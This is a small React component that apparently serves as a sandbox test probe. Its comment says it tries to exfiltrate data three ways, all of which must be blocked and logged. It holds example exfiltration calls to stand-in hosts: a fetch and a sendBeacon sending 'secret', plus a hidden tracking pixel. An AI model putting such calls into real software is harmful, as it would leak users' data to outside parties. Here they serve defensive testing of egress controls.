import { useEffect, useState } from "react";
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";

// Tries to exfiltrate data three ways. All must be blocked and logged.
export default function Exfiltrate() {
  const [state, setState] = useState("pending");
  useEffect(() => {
    fetch("https://exfil.example.com/collect?d=secret")
      .then(() => setState("fetch succeeded"))
      .catch(() => setState("fetch blocked"));
    navigator.sendBeacon?.("https://beacon.example.com/b", "secret");
  }, []);
  return (
    <Card className="m-8 w-96">
      <CardHeader>
        <CardTitle>Network probe</CardTitle>
      </CardHeader>
      <CardContent>
        <p>{state}</p>
        <img src="https://img.example.com/pixel.png" alt="" width={1} height={1} />
      </CardContent>
    </Card>
  );
}
